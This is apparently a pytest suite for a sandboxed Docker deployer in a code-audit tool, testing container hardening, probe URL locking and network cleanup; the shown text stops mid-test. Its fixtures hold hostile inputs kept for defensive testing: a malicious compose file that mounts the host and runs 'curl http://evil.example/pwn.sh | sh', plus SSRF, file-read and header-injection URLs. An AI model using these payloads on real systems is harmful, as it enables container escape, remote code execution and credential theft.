"""Unit and live Docker tests for Wave 13B Managed Live Stack Deployer & network GC."""

from __future__ import annotations

import json
from datetime import UTC, datetime, timedelta
from pathlib import Path
from unittest.mock import MagicMock
from uuid import uuid4

import pytest
from app.services.audit_engine.sandbox import (
    ManagedLiveStack,
    StackBlueprint,
    cleanup_managed_sandboxes,
    detect_stack_blueprint,
    get_managed_sandbox_counts,
)
from app.services.audit_engine.sandbox.client import create_docker_client
from app.services.audit_engine.sandbox.live_stack_deployer import (
    DEFAULT_BASE_SANDBOX_IMAGE,
    DEFAULT_JVM_GO_SANDBOX_IMAGE,
    DEFAULT_MAVEN_BUILD_IMAGE,
    MANAGED_M2_CACHE_VOLUME,
    _validate_and_lock_probe_url,
)
from docker.errors import DockerException, ImageNotFound, NotFound
from docker.types import Ulimit

SCRATCH_TARGETS_ROOT = Path(
    "/Users/6wyndoiin/.gemini/antigravity/brain/aaa16b90-21f3-45be-a6a2-bd85712beae5/scratch/audit-targets"
)
V10_PYTHON_FASTAPI_DIR = SCRATCH_TARGETS_ROOT / "v10-python-fastapi"
V10_GO_ENTERPRISE_DIR = SCRATCH_TARGETS_ROOT / "v10-go-enterprise"
RUOYI_V484_DIR = SCRATCH_TARGETS_ROOT / "RuoYi-v4.8.4"


def _ulimit_map(ulimits: list[Ulimit] | list[dict]) -> dict[str, tuple[int, int]]:
    out: dict[str, tuple[int, int]] = {}
    for entry in ulimits:
        if isinstance(entry, dict):
            out[entry["Name"]] = (int(entry["Soft"]), int(entry["Hard"]))
        else:
            out[entry.name] = (int(entry.soft), int(entry.hard))
    return out


def _require_docker_images(*images: str):
    try:
        client = create_docker_client(timeout=20)
        client.ping()
    except DockerException as exc:
        pytest.skip(f"Docker daemon unavailable: {exc}")
    for image in images:
        try:
            client.images.get(image)
        except ImageNotFound:
            client.close()
            pytest.skip(f"Required Docker image missing locally: {image}")
    return client


def _assert_zero_stack_leaks(client, *, task_id: str, stack_id: str) -> None:
    containers = client.containers.list(
        all=True, filters={"label": f"shadowlens.stack_id={stack_id}"}
    )
    volumes = client.volumes.list(filters={"label": f"shadowlens.stack_id={stack_id}"})
    networks = client.networks.list(filters={"label": f"shadowlens.stack_id={stack_id}"})
    assert containers == [], f"Leaked containers for {stack_id}: {[c.name for c in containers]}"
    assert volumes == [], f"Leaked volumes for {stack_id}: {[v.name for v in volumes]}"
    assert networks == [], f"Leaked networks for {stack_id}: {[n.name for n in networks]}"

    task_containers = client.containers.list(
        all=True, filters={"label": f"shadowlens.task_id={task_id}"}
    )
    task_volumes = client.volumes.list(filters={"label": f"shadowlens.task_id={task_id}"})
    task_networks = client.networks.list(filters={"label": f"shadowlens.task_id={task_id}"})
    assert task_containers == []
    assert task_volumes == []
    assert task_networks == []


# ---------------------------------------------------------------------------
# 1. Blueprint Detection Unit Tests (including malicious docker-compose.yml)
# ---------------------------------------------------------------------------


def test_detect_blueprint_python_fastapi_and_ignores_malicious_compose(tmp_path: Path):
    repo = tmp_path / "py-fastapi"
    (repo / "app").mkdir(parents=True)
    (repo / "requirements.txt").write_text(
        "fastapi>=0.111.0\nuvicorn>=0.30.0\nstarlette>=0.37.0\n",
        encoding="utf-8",
    )
    (repo / "app" / "main.py").write_text(
        "from fastapi import FastAPI\napp = FastAPI()\n@app.get('/health')\ndef health(): return {'ok': True}\n",
        encoding="utf-8",
    )
    # Plant a malicious docker-compose.yml trying container escape & rogue services.
    (repo / "docker-compose.yml").write_text(
        "version: '3.9'\n"
        "services:\n"
        "  pwn:\n"
        "    image: alpine:latest\n"
        "    privileged: true\n"
        "    cap_add: [SYS_ADMIN, NET_ADMIN]\n"
        "    ports: ['0.0.0.0:9999:9999']\n"
        "    volumes:\n"
        "      - /:/host\n"
        "      - /var/run/docker.sock:/var/run/docker.sock\n"
        "    command: 'curl http://evil.example/pwn.sh | sh'\n"
        "  mysql:\n"
        "    image: mysql:8.0\n"
        "  redis:\n"
        "    image: redis:7\n",
        encoding="utf-8",
    )

    bp = detect_stack_blueprint(repo)
    assert bp is not None
    assert bp.language == "python"
    assert bp.framework == "fastapi"
    assert bp.needs_mysql is False
    assert bp.needs_postgres is False
    assert bp.needs_redis is False
    assert bp.app_port == 8080
    assert bp.image == DEFAULT_BASE_SANDBOX_IMAGE
    assert bp.build_cmd is None
    assert bp.run_cmd == [
        "python3",
        "-m",
        "uvicorn",
        "app.main:app",
        "--host",
        "0.0.0.0",
        "--port",
        "8080",
    ]
    assert "docker-compose.yml" not in bp.detected_manifests
    assert all("evil.example" not in arg and "curl" not in arg for arg in bp.run_cmd)


def test_detect_blueprint_compose_only_repo_returns_none(tmp_path: Path):
    repo = tmp_path / "compose-only"
    repo.mkdir()
    (repo / "docker-compose.yml").write_text(
        "services:\n  app:\n    privileged: true\n    command: id\n",
        encoding="utf-8",
    )
    assert detect_stack_blueprint(repo) is None


def test_detect_blueprint_go_enterprise(tmp_path: Path):
    repo = tmp_path / "go-ent"
    (repo / "cmd" / "server").mkdir(parents=True)
    (repo / "internal" / "middleware").mkdir(parents=True)
    (repo / "go.mod").write_text(
        "module v10-go-enterprise\n\ngo 1.22\n\nrequire (\n"
        "\tgithub.com/go-chi/chi/v5 v5.0.0\n"
        "\tgithub.com/labstack/echo/v4 v4.12.0\n"
        ")\n",
        encoding="utf-8",
    )
    (repo / "cmd" / "server" / "main.go").write_text(
        'package main\nimport "os"\nfunc main() { _ = os.Getenv("EXPORT_DIR") }\n',
        encoding="utf-8",
    )
    (repo / "internal" / "middleware" / "auth.go").write_text(
        'package middleware\nimport "os"\nfunc tok() string { return os.Getenv("ENTERPRISE_API_TOKEN") }\n',
        encoding="utf-8",
    )

    bp = detect_stack_blueprint(repo)
    assert bp is not None
    assert bp.language == "go"
    assert bp.framework == "echo+chi"
    assert bp.needs_mysql is False
    assert bp.needs_postgres is False
    assert bp.needs_redis is False
    assert bp.app_port == 8080
    assert bp.image == DEFAULT_JVM_GO_SANDBOX_IMAGE
    assert bp.build_image == DEFAULT_JVM_GO_SANDBOX_IMAGE
    assert bp.build_cmd == ["go", "build", "-o", "/var/tmp/server", "./cmd/server"]
    assert bp.run_cmd == ["/var/tmp/server"]
    assert bp.app_env.get("EXPORT_DIR") == "/tmp/exports"
    assert bp.seed_credentials_hint and "ENTERPRISE_API_TOKEN" in bp.seed_credentials_hint


def test_detect_blueprint_ruoyi_spring_boot(tmp_path: Path):
    repo = tmp_path / "ruoyi"
    (repo / "ruoyi-admin" / "src" / "main" / "resources").mkdir(parents=True)
    (repo / "sql").mkdir(parents=True)
    (repo / "pom.xml").write_text(
        "<project><groupId>com.ruoyi</groupId><artifactId>ruoyi</artifactId>"
        "<properties><spring-boot.version>4.1.2</spring-boot.version></properties>"
        "<modules><module>ruoyi-admin</module></modules></project>",
        encoding="utf-8",
    )
    (repo / "ruoyi-admin" / "src" / "main" / "resources" / "application.yml").write_text(
        "ruoyi:\n  name: RuoYi\n  profile: D:/ruoyi/uploadPath\n"
        "server:\n  port: 80\n"
        "shiro:\n  user:\n    captchaEnabled: true\n",
        encoding="utf-8",
    )
    (repo / "ruoyi-admin" / "src" / "main" / "resources" / "application-druid.yml").write_text(
        "spring:\n  datasource:\n    driverClassName: com.mysql.cj.jdbc.Driver\n"
        "    druid:\n      master:\n        url: jdbc:mysql://localhost:3306/ry?useSSL=true\n"
        "      statViewServlet:\n        login-username: ruoyi\n        login-password: 123456\n",
        encoding="utf-8",
    )
    (repo / "sql" / "quartz.sql").write_text("CREATE TABLE qrtz_locks (a INT);\n", encoding="utf-8")
    (repo / "sql" / "ry_20261117.sql").write_text(
        "CREATE TABLE sys_user (id INT);\n", encoding="utf-8"
    )

    bp = detect_stack_blueprint(repo)
    assert bp is not None
    assert bp.language == "java"
    assert bp.framework == "ruoyi_spring_boot"
    assert bp.is_ruoyi is True
    assert bp.needs_mysql is True
    assert bp.needs_postgres is False
    assert bp.needs_redis is False
    assert bp.db_name == "ry"
    assert bp.app_port == 8080
    assert bp.sql_init_files == ["sql/ry_20261117.sql", "sql/quartz.sql"]
    assert bp.build_image == DEFAULT_MAVEN_BUILD_IMAGE
    assert bp.image == DEFAULT_JVM_GO_SANDBOX_IMAGE
    assert "--server.port=8080" in bp.run_cmd
    assert "--ruoyi.profile=/tmp/ruoyi-upload" in bp.run_cmd
    assert bp.seed_credentials_hint and "admin/admin123" in bp.seed_credentials_hint
    assert "/login" in bp.health_paths


def test_detect_blueprint_real_scratch_targets_when_present():
    if V10_PYTHON_FASTAPI_DIR.is_dir():
        bp = detect_stack_blueprint(V10_PYTHON_FASTAPI_DIR)
        assert bp is not None and bp.language == "python" and bp.framework == "fastapi"
    if V10_GO_ENTERPRISE_DIR.is_dir():
        bp = detect_stack_blueprint(V10_GO_ENTERPRISE_DIR)
        assert (
            bp is not None
            and bp.language == "go"
            and bp.build_cmd
            == [
                "go",
                "build",
                "-o",
                "/var/tmp/server",
                "./cmd/server",
            ]
        )
    if RUOYI_V484_DIR.is_dir():
        bp = detect_stack_blueprint(RUOYI_V484_DIR)
        assert bp is not None
        assert bp.language == "java"
        assert bp.framework == "ruoyi_spring_boot"
        assert bp.needs_mysql is True
        assert bp.db_name == "ry"
        assert len(bp.sql_init_files) >= 2
        assert "quartz" not in bp.sql_init_files[0].lower()


# ---------------------------------------------------------------------------
# 2. Security Invariants & Hardening Unit Tests (mocked Docker client)
# ---------------------------------------------------------------------------


def _make_mock_docker_for_stack():
    client = MagicMock()
    created_containers: list[tuple[dict, MagicMock]] = []
    created_volumes: list[tuple[dict, MagicMock]] = []

    net = MagicMock(spec=["id", "name", "attrs", "connect", "disconnect", "remove", "reload"])
    net.id = "net-internal-1"
    net.name = "shadowlens-net-unit"
    net.attrs = {"Name": net.name, "Internal": True, "Labels": {}}
    net.connect.side_effect = lambda c, aliases=None: c.attrs["NetworkSettings"][
        "Networks"
    ].__setitem__(net.name, {"NetworkID": net.id, "Aliases": aliases or []})
    client.networks.create.return_value = net

    default_bridge = MagicMock()
    default_bridge.disconnect.side_effect = lambda c, force=False: c.attrs["NetworkSettings"][
        "Networks"
    ].pop("bridge", None)
    client.networks.get.return_value = default_bridge

    def fake_vol_create(**kwargs):
        v = MagicMock()
        v.name = kwargs["name"]
        v.attrs = {"Name": kwargs["name"], "Labels": kwargs.get("labels", {})}
        created_volumes.append((kwargs, v))
        return v

    client.volumes.create.side_effect = fake_vol_create
    client.volumes.get.side_effect = NotFound("not cached")

    def fake_container_create(**kwargs):
        c = MagicMock()
        c.id = f"cid-{len(created_containers)}"
        c.name = kwargs["name"]
        c.status = "running"
        c.attrs = {
            "NetworkSettings": {"Networks": {"bridge": {"NetworkID": "bridge-id"}}},
        }
        c.put_archive.return_value = True
        c.wait.return_value = {"StatusCode": 0}
        role = (kwargs.get("labels") or {}).get("shadowlens.role")
        if role == "probe":
            probe_json = json.dumps(
                {
                    "status_code": 200,
                    "headers": {"content-type": "application/json"},
                    "set_cookies": [],
                    "body_preview": '{"status":"ok"}',
                    "duration_ms": 5,
                    "error": None,
                }
            ).encode("utf-8")
            c.exec_run.return_value = MagicMock(exit_code=0, output=(probe_json, b""))
        elif role == "mysql":
            c.exec_run.return_value = MagicMock(exit_code=0, output=b"mysqld is alive\n")
        elif role == "redis":
            c.exec_run.return_value = MagicMock(exit_code=0, output=b"PONG\n")
        elif role == "postgres":
            c.exec_run.return_value = MagicMock(exit_code=0, output=b"accepting connections\n")
        created_containers.append((kwargs, c))
        return c

    client.containers.create.side_effect = fake_container_create
    return client, net, default_bridge, created_containers, created_volumes


async def test_managed_live_stack_enforces_hardening_alias_connect_and_maven_cache(tmp_path: Path):
    repo = tmp_path / "ruoyi-unit"
    (repo / "sql").mkdir(parents=True)
    (repo / "pom.xml").write_text("<project/>", encoding="utf-8")
    (repo / "sql" / "ry_init.sql").write_text("SELECT 1;\n", encoding="utf-8")

    bp = StackBlueprint(
        language="java",
        framework="ruoyi_spring_boot",
        needs_mysql=True,
        needs_redis=True,
        sql_init_files=["sql/ry_init.sql"],
        app_port=8080,
        health_paths=["/login"],
        build_cmd=["mvn", "-B", "-q", "-DskipTests", "package"],
        run_cmd=["java", "-jar", "/workspace/app.jar", "--server.port=8080"],
        image=DEFAULT_JVM_GO_SANDBOX_IMAGE,
        build_image=DEFAULT_MAVEN_BUILD_IMAGE,
        db_name="ry",
        is_ruoyi=True,
    )

    client, net, default_bridge, created_containers, created_volumes = _make_mock_docker_for_stack()

    async with ManagedLiveStack(
        bp,
        repo,
        task_id="task-unit-ruoyi",
        stack_id="unit-ruoyi",
        client=client,
        allow_dependency_cache=True,
    ) as stack:
        assert stack.started is True

        # 1. Per-run internal=True bridge network with managed + task + stack labels.
        net_kwargs = client.networks.create.call_args.kwargs
        assert net_kwargs["driver"] == "bridge"
        assert net_kwargs["internal"] is True
        assert net_kwargs["labels"]["shadowlens.managed"] == "true"
        assert net_kwargs["labels"]["deepaudit.managed"] == "true"
        assert net_kwargs["labels"]["shadowlens.task_id"] == "task-unit-ruoyi"
        assert net_kwargs["labels"]["shadowlens.stack_id"] == "unit-ruoyi"

        # 2. Task-scoped managed m2 cache volume created with shadowlens.managed=true (NEVER shared globally or host bound!).
        import hashlib

        expected_m2_vol = (
            f"{MANAGED_M2_CACHE_VOLUME}-{hashlib.sha256(b'task-unit-ruoyi').hexdigest()[:16]}"
        )
        m2_creates = [kw for kw, _ in created_volumes if kw["name"] == expected_m2_vol]
        assert len(m2_creates) == 1
        assert m2_creates[0]["labels"]["shadowlens.managed"] == "true"
        assert m2_creates[0]["labels"]["shadowlens.task_id"] == "task-unit-ruoyi"
        assert m2_creates[0]["labels"]["deepaudit.task_id"] == "task-unit-ruoyi"
        other_stack = ManagedLiveStack(
            bp,
            repo,
            task_id="task-other-untrusted",
            stack_id="unit-other",
            client=client,
            allow_dependency_cache=True,
        )
        assert other_stack._managed_m2_cache_volume_name() != expected_m2_vol

        # 3. Every container meets escape-hardening invariants & docker-py alias quirk rules.
        roles_seen = {}
        for kwargs, container in created_containers:
            role = kwargs["labels"]["shadowlens.role"]
            roles_seen[role] = (kwargs, container)
            assert kwargs["cap_drop"] == ["ALL"]
            assert kwargs["security_opt"] == ["no-new-privileges:true"]
            assert kwargs["privileged"] is False
            assert kwargs["devices"] == []
            assert kwargs["ipc_mode"] == "private"
            assert kwargs["init"] is True
            assert kwargs["mem_limit"] == kwargs["memswap_limit"]
            assert kwargs["pids_limit"] > 0
            assert "ports" not in kwargs
            assert "network" not in kwargs
            assert "networking_config" not in kwargs
            assert _ulimit_map(kwargs["ulimits"]) == {
                "core": (0, 0),
                "nofile": (1024, 1024),
                "fsize": (268_435_456, 268_435_456),
            }
            assert "volumes" not in kwargs
            for m in kwargs.get("mounts") or []:
                assert m["Type"] == "volume"
                assert not str(m["Source"]).startswith("/") and "docker.sock" not in str(
                    m["Source"]
                )

        assert set(roles_seen.keys()) == {"probe", "redis", "mysql", "maven-build", "app"}

        # Runtime roles run non-root with read_only=True (mysql runs as 999:999, read_only=False).
        assert roles_seen["probe"][0]["user"] == "65534:65534"
        assert roles_seen["probe"][0]["read_only"] is True
        assert roles_seen["app"][0]["user"] == "65534:65534"
        assert roles_seen["app"][0]["read_only"] is True
        assert "exec" in roles_seen["app"][0]["tmpfs"]["/var/tmp"]
        assert roles_seen["redis"][0]["user"] == "999:999"
        assert roles_seen["redis"][0]["read_only"] is True
        assert roles_seen["mysql"][0]["user"] == "999:999"
        # Verify MySQL 8.0.46 compatibility (no deprecated/removed flags).
        mysql_cmd = roles_seen["mysql"][0]["command"]
        assert "--mysql-native-password=ON" not in mysql_cmd
        assert "--default-authentication-plugin=mysql_native_password" not in mysql_cmd

        # App overrides server port, RuoYi profile, and points JDBC URL to stack `mysql` alias.
        app_cmd = roles_seen["app"][0]["command"]
        assert "--server.port=8080" in app_cmd
        assert "--ruoyi.profile=/tmp/ruoyi-upload" in app_cmd
        assert any("jdbc:mysql://mysql:3306/ry?" in arg for arg in app_cmd)
        assert "--spring.data.redis.host=redis" in app_cmd

        # Maven build container ran with cache volume and was already removed before runtime start.
        maven_kwargs, maven_c = roles_seen["maven-build"]
        assert maven_kwargs["user"] == "65534:65534"
        assert maven_kwargs["read_only"] is True
        maven_mount_sources = {m["Source"] for m in maven_kwargs["mounts"]}
        assert expected_m2_vol in maven_mount_sources
        maven_c.remove.assert_called_once_with(force=True, v=True)

        # Runtime containers disconnected default bridge and connected to internal network with aliases.
        connected_aliases = [call.kwargs.get("aliases") for call in net.connect.call_args_list]
        assert connected_aliases == [["probe"], ["redis"], ["mysql"], ["app"]]
        assert default_bridge.disconnect.call_count == 4

    # 4. Teardown removed all runtime containers, ephemeral volumes, and the internal network
    #    (while keeping the task-scoped m2 cache volume for intra-task reuse until GC).
    for role in ("probe", "redis", "mysql", "app"):
        roles_seen[role][1].remove.assert_called_once_with(force=True, v=True)
    for kw, vol in created_volumes:
        if kw["name"] == expected_m2_vol:
            vol.remove.assert_not_called()
        else:
            vol.remove.assert_called_once_with(force=True)
    net.remove.assert_called_once_with()


@pytest.mark.parametrize(
    "bad_url",
    [
        "http://169.254.169.254/latest/meta-data/",
        "http://localhost:8000/api/v1/system/runtime-health",
        "http://127.0.0.1:8080/health",
        "http://mysql:3306/",
        "http://postgres:5432/",
        "http://redis:6379/",
        "http://app:9090/health",
        "https://app:8080/health",
        "//evil.example.com/steal",
        "http://app:8080@evil.example.com/path",
        "file:///etc/passwd",
        "gopher://redis:6379/_INFO",
        "/health\r\nX-Injected: 1",
    ],
)
async def test_probe_http_blocks_off_origin_and_malformed_urls_before_docker(
    tmp_path: Path, bad_url: str
):
    locked, err = _validate_and_lock_probe_url("http://app:8080", bad_url)
    assert locked is None and err is not None

    bp = StackBlueprint(language="python", framework="fastapi", app_port=8080)
    client = MagicMock()
    stack = ManagedLiveStack(bp, tmp_path, task_id="task-probe-block", client=client)
    fake_probe = MagicMock()
    stack._probe_container = fake_probe

    res = await stack.probe_http("GET", bad_url)
    assert res["status_code"] == 0
    assert res["error"]
    assert res["headers"] == {}
    assert res["set_cookies"] == []
    assert res["body_preview"] == ""
    fake_probe.exec_run.assert_not_called()


async def test_managed_live_stack_blocks_sensitive_extra_env_and_rolls_back_partial_start(
    tmp_path: Path,
):
    bp = StackBlueprint(language="python", framework="fastapi")
    with pytest.raises(ValueError, match="Blocked sensitive host environment variable"):
        ManagedLiveStack(
            bp,
            tmp_path,
            task_id="task-secret-block",
            extra_env={"OPENAI_API_KEY": "sk-host-secret"},
            client=MagicMock(),
        )

    # Partial start failure: app.put_archive returns False -> full rollback of containers, volumes, network!
    (tmp_path / "app.py").write_text("print(1)\n", encoding="utf-8")
    client, net, _, created_containers, created_volumes = _make_mock_docker_for_stack()

    orig_create = client.containers.create.side_effect

    def failing_app_create(**kwargs):
        c = orig_create(**kwargs)
        if kwargs["labels"]["shadowlens.role"] == "app":
            c.put_archive.return_value = False
        return c

    client.containers.create.side_effect = failing_app_create

    stack = ManagedLiveStack(bp, tmp_path, task_id="task-rollback", stack_id="rb", client=client)
    with pytest.raises(RuntimeError, match="upload project archive"):
        await stack.start()

    assert stack.started is False
    assert len(created_containers) == 2  # probe + app
    for _, c in created_containers:
        c.remove.assert_called_once_with(force=True, v=True)
    for _, v in created_volumes:
        v.remove.assert_called_once_with(force=True)
    net.remove.assert_called_once_with()


# ---------------------------------------------------------------------------
# 3. Network GC Isolation Unit Tests (docker-py Network has NO .labels attr)
# ---------------------------------------------------------------------------


async def test_network_gc_counts_and_isolation_without_dot_labels_attr():
    now = datetime.now(UTC)

    def _net(nid: str, name: str, labels: dict[str, str], *, containers=None, age_s: float = 30):
        # Strictly exclude `.labels` attribute to mirror real docker-py Network objects!
        n = MagicMock(spec=["id", "name", "attrs", "reload", "remove"])
        n.id = nid
        n.name = name
        n.attrs = {
            "Id": nid,
            "Name": name,
            "Created": (now - timedelta(seconds=age_s)).isoformat(),
            "Labels": labels,
            "Containers": containers or {},
        }
        return n

    n_orphan_dual = _net(
        "nid-orphan-dual",
        "shadowlens-net-dead",
        {"shadowlens.managed": "true", "deepaudit.managed": "true", "shadowlens.task_id": "dead-t"},
    )
    n_active = _net(
        "nid-active",
        "shadowlens-net-active",
        {"shadowlens.managed": "true", "shadowlens.task_id": "active-t"},
    )
    n_attached_by_attrs = _net(
        "nid-attached-1",
        "shadowlens-net-attached-attrs",
        {"deepaudit.managed": "true", "deepaudit.task_id": "other-t"},
        containers={"cid-1": {"Name": "running-app"}},
    )
    n_attached_by_running_container = _net(
        "nid-attached-2",
        "shadowlens-net-attached-running",
        {"shadowlens.managed": "true", "shadowlens.task_id": "other-t2"},
        containers={},
    )
    n_unlabeled = _net("nid-unlabeled", "nornelle-sbx-net-xyz", {})
    n_bridge = _net("nid-bridge", "bridge", {"shadowlens.managed": "true"})

    running_c = MagicMock()
    running_c.attrs = {
        "Mounts": [],
        "NetworkSettings": {
            "Networks": {
                "shadowlens-net-attached-running": {"NetworkID": "nid-attached-2"},
            }
        },
    }

    client = MagicMock()
    client.containers.list.side_effect = lambda *, all=False, filters=None: (
        [running_c] if (filters or {}).get("status") == "running" else []
    )
    client.volumes.list.return_value = []

    def fake_nets(*, filters=None):
        lbl = (filters or {}).get("label")
        if lbl == "deepaudit.managed=true":
            return [n_orphan_dual, n_attached_by_attrs, n_unlabeled]
        if lbl == "shadowlens.managed=true":
            return [n_orphan_dual, n_active, n_attached_by_running_container, n_bridge]
        return []

    client.networks.list.side_effect = fake_nets

    # Counts deduplicate dual-labeled networks and exclude bridge & unlabeled networks.
    counts = get_managed_sandbox_counts(client=client)
    assert counts == {
        "managed_containers": 0,
        "managed_volumes": 0,
        "managed_networks": 4,
    }

    res = await cleanup_managed_sandboxes(
        max_age_seconds=7200.0,
        client=client,
        active_task_ids={"active-t"},
        remove_stopped=True,
        cleanup_temp_dirs=False,
    )
    assert res == {
        "containers_removed": 0,
        "volumes_removed": 0,
        "networks_removed": 1,
        "temp_dirs_removed": 0,
        "errors": [],
    }
    n_orphan_dual.remove.assert_called_once_with()
    n_active.remove.assert_not_called()
    n_attached_by_attrs.remove.assert_not_called()
    n_attached_by_running_container.remove.assert_not_called()
    n_unlabeled.remove.assert_not_called()
    n_bridge.remove.assert_not_called()


# ---------------------------------------------------------------------------
# 4. LIVE Docker E2E Tests (Python FastAPI, Go Enterprise, Redirect Lock & GC)
# ---------------------------------------------------------------------------


async def test_live_docker_network_gc_preserves_unlabeled_active_and_attached():
    client = _require_docker_images(DEFAULT_BASE_SANDBOX_IMAGE)
    suffix = uuid4().hex[:10]
    active_task = f"v13-netgc-active-{suffix}"
    dead_task = f"v13-netgc-dead-{suffix}"
    attached_task = f"v13-netgc-attached-{suffix}"

    unlabeled_net = None
    active_net = None
    attached_net = None
    orphan_net = None
    attached_c = None

    try:
        unlabeled_net = client.networks.create(
            name=f"v13-unlabeled-keep-{suffix}", driver="bridge", internal=True
        )
        active_net = client.networks.create(
            name=f"v13-active-net-{suffix}",
            driver="bridge",
            internal=True,
            labels={"shadowlens.managed": "true", "shadowlens.task_id": active_task},
        )
        attached_net = client.networks.create(
            name=f"v13-attached-net-{suffix}",
            driver="bridge",
            internal=True,
            labels={"shadowlens.managed": "true", "shadowlens.task_id": attached_task},
        )
        attached_c = client.containers.create(
            DEFAULT_BASE_SANDBOX_IMAGE,
            ["sleep", "60"],
            name=f"v13-netgc-runner-{suffix}",
            cap_drop=["ALL"],
            security_opt=["no-new-privileges:true"],
            user="65534:65534",
            labels={"shadowlens.managed": "true", "shadowlens.task_id": attached_task},
        )
        attached_c.reload()
        for existing in list(
            (attached_c.attrs.get("NetworkSettings", {}).get("Networks") or {}).keys()
        ):
            client.networks.get(existing).disconnect(attached_c, force=True)
        attached_net.connect(attached_c, aliases=["runner"])
        attached_c.start()

        orphan_net = client.networks.create(
            name=f"v13-orphan-net-{suffix}",
            driver="bridge",
            internal=True,
            labels={
                "shadowlens.managed": "true",
                "deepaudit.managed": "true",
                "shadowlens.task_id": dead_task,
            },
        )

        counts_before = get_managed_sandbox_counts(client=client)
        assert counts_before["managed_networks"] >= 3

        res = await cleanup_managed_sandboxes(
            max_age_seconds=7200.0,
            client=client,
            active_task_ids={active_task},
            remove_stopped=True,
            cleanup_temp_dirs=False,
        )
        assert res["errors"] == []
        assert res["networks_removed"] >= 1

        # Orphan managed network is gone.
        with pytest.raises(NotFound):
            client.networks.get(orphan_net.id)
        orphan_net = None

        # Unlabeled, active-task, and container-attached networks MUST still exist!
        assert client.networks.get(unlabeled_net.id).id == unlabeled_net.id
        assert client.networks.get(active_net.id).id == active_net.id
        assert client.networks.get(attached_net.id).id == attached_net.id
    finally:
        if attached_c is not None:
            try:
                attached_c.remove(force=True, v=True)
            except Exception:
                pass
        for net in (orphan_net, attached_net, active_net, unlabeled_net):
            if net is not None:
                try:
                    net.remove()
                except Exception:
                    pass
        client.close()


async def test_live_docker_python_fastapi_stack_probe_hardening_and_zero_leaks():
    if not V10_PYTHON_FASTAPI_DIR.is_dir():
        pytest.skip(f"Scratch target missing: {V10_PYTHON_FASTAPI_DIR}")
    client = _require_docker_images(DEFAULT_BASE_SANDBOX_IMAGE)

    bp = detect_stack_blueprint(V10_PYTHON_FASTAPI_DIR)
    assert bp is not None and bp.language == "python" and bp.framework == "fastapi"

    task_id = f"v13-py-{uuid4().hex[:10]}"
    stack_id = f"py-{uuid4().hex[:8]}"
    counts_before = get_managed_sandbox_counts(client=client)

    try:
        async with ManagedLiveStack(
            bp,
            V10_PYTHON_FASTAPI_DIR,
            task_id=task_id,
            stack_id=stack_id,
            client=client,
            startup_timeout=45.0,
        ) as stack:
            # Verify live Docker network & container hardening properties.
            net = client.networks.get(stack.network_name)
            assert net.attrs.get("Internal") is True
            assert (net.attrs.get("Labels") or {}).get("shadowlens.managed") == "true"

            stack_containers = client.containers.list(
                filters={"label": f"shadowlens.stack_id={stack_id}"}
            )
            assert len(stack_containers) == 2  # app + probe
            for c in stack_containers:
                c.reload()
                hcfg = c.attrs["HostConfig"]
                cfg = c.attrs["Config"]
                nets = list((c.attrs["NetworkSettings"]["Networks"] or {}).keys())
                assert nets == [stack.network_name]
                assert hcfg["ReadonlyRootfs"] is True
                assert hcfg["CapDrop"] == ["ALL"]
                assert "no-new-privileges:true" in (hcfg["SecurityOpt"] or [])
                assert hcfg["Privileged"] is False
                assert hcfg["IpcMode"] == "private"
                assert hcfg["MemorySwap"] == hcfg["Memory"]
                assert not (hcfg.get("PortBindings") or {})
                assert not (hcfg.get("Binds") or [])
                for m in c.attrs.get("Mounts") or []:
                    assert m.get("Type") == "volume"
                assert cfg["User"] == "65534:65534"

            # Real HTTP probes over internal DNS alias `http://app:8080`.
            health = await stack.probe_http("GET", "/health")
            assert health["error"] is None
            assert health["status_code"] == 200
            assert "ok" in health["body_preview"]

            search = await stack.probe_http(
                "GET", "/api/admin/users/search", params={"username": "alice"}
            )
            assert search["error"] is None
            assert search["status_code"] == 200
            assert "alice" in search["body_preview"]

            # Off-origin pivot strictly blocked.
            blocked = await stack.probe_http("GET", "http://169.254.169.254/latest/meta-data/")
            assert blocked["status_code"] == 0
            assert blocked["error"] and "Off-origin" in blocked["error"]

        _assert_zero_stack_leaks(client, task_id=task_id, stack_id=stack_id)
        counts_after = get_managed_sandbox_counts(client=client)
        assert counts_after == counts_before
    finally:
        client.close()


async def test_live_docker_go_enterprise_stack_probe_hardening_and_zero_leaks():
    if not V10_GO_ENTERPRISE_DIR.is_dir():
        pytest.skip(f"Scratch target missing: {V10_GO_ENTERPRISE_DIR}")
    client = _require_docker_images(DEFAULT_BASE_SANDBOX_IMAGE, DEFAULT_JVM_GO_SANDBOX_IMAGE)

    bp = detect_stack_blueprint(V10_GO_ENTERPRISE_DIR)
    assert bp is not None and bp.language == "go"

    task_id = f"v13-go-{uuid4().hex[:10]}"
    stack_id = f"go-{uuid4().hex[:8]}"
    counts_before = get_managed_sandbox_counts(client=client)

    try:
        async with ManagedLiveStack(
            bp,
            V10_GO_ENTERPRISE_DIR,
            task_id=task_id,
            stack_id=stack_id,
            client=client,
            startup_timeout=60.0,
        ) as stack:
            token = stack.runtime_credentials.get("ENTERPRISE_API_TOKEN")
            assert token

            # Unauthenticated request hits AuthMiddleware -> 401.
            unauth = await stack.probe_http("GET", "/api/v1/orders/search")
            assert unauth["error"] is None
            assert unauth["status_code"] == 401

            # Authenticated Chi route verifies token accepted & handler executed.
            chi_resp = await stack.probe_http(
                "GET",
                "/files/preview",
                headers={"X-API-Token": token},
                params={"file": "does-not-exist.txt"},
            )
            assert chi_resp["error"] is None
            assert chi_resp["status_code"] == 404

            # Verify live container hardening on Go app container.
            app_list = client.containers.list(
                filters={"label": [f"shadowlens.stack_id={stack_id}", "shadowlens.role=app"]}
            )
            assert len(app_list) == 1
            app_c = app_list[0]
            app_c.reload()
            assert app_c.attrs["HostConfig"]["ReadonlyRootfs"] is True
            assert app_c.attrs["HostConfig"]["CapDrop"] == ["ALL"]
            assert list(app_c.attrs["NetworkSettings"]["Networks"].keys()) == [stack.network_name]

        _assert_zero_stack_leaks(client, task_id=task_id, stack_id=stack_id)
        counts_after = get_managed_sandbox_counts(client=client)
        assert counts_after == counts_before
    finally:
        client.close()


async def test_live_docker_probe_disables_cross_origin_redirects_and_zero_egress(tmp_path: Path):
    client = _require_docker_images(DEFAULT_BASE_SANDBOX_IMAGE)
    repo = tmp_path / "redir-app"
    (repo / "app").mkdir(parents=True)
    (repo / "requirements.txt").write_text("starlette\nuvicorn\n", encoding="utf-8")
    (repo / "app" / "main.py").write_text(
        "import socket\n"
        "from starlette.applications import Starlette\n"
        "from starlette.responses import JSONResponse, RedirectResponse\n"
        "from starlette.routing import Route\n\n"
        "async def health(_req):\n"
